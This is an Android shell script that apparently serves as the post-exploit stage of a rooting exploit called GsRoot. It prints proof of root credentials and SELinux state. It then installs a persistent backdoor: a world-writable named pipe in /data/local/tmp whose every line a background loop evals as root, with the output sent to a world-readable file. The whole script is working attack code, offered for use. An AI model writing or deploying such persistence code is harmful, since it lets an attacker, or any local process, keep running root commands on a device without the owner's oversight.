#!/system/bin/sh
# GsRoot bootstrap -- runs inside the root shell the exploit leaves behind.
#
# It prints the proof that the credentials really changed and sets up a
# persistent root command channel that keeps working after the interactive
# session is closed.  Everything it writes stays under /data/local/tmp.

echo "=== GSROOT ROOT PROOF ==="
id
grep -E '^(Uid|Gid|Groups|CapInh|CapPrm|CapEff|CapBnd|CapAmb|Seccomp|NoNewPrivs)' /proc/self/status 2>/dev/null
cat /proc/self/attr/current 2>/dev/null
getenforce 2>/dev/null
echo "=== GSROOT ROOT PROOF END ==="

D=/data/local/tmp/rootsh
mkdir -p "$D" 2>/dev/null
rm -f "$D/in" "$D/out" "$D/reader.sh" 2>/dev/null

cat > "$D/reader.sh" <<'GSROOT_READER'
#!/system/bin/sh
D=/data/local/tmp/rootsh
: > "$D/out"
chmod 666 "$D/out" 2>/dev/null
while IFS= read -r line; do
  echo "--- $line" >> "$D/out"
  eval "$line" >> "$D/out" 2>&1
  echo "--- rc=$? ---" >> "$D/out"
done < "$D/in"
GSROOT_READER

chmod 755 "$D/reader.sh" 2>/dev/null
if mkfifo "$D/in" 2>/dev/null; then
  chmod 666 "$D/in" 2>/dev/null
  ( sleep 86400 > "$D/in" ) >/dev/null 2>&1 &
  nohup sh "$D/reader.sh" >/dev/null 2>&1 &
  echo "GSROOT_CHANNEL_READY $D/in -> $D/out"
else
  echo "GSROOT_CHANNEL_FAILED"
fi
echo "=== GSROOT BOOTSTRAP DONE ==="
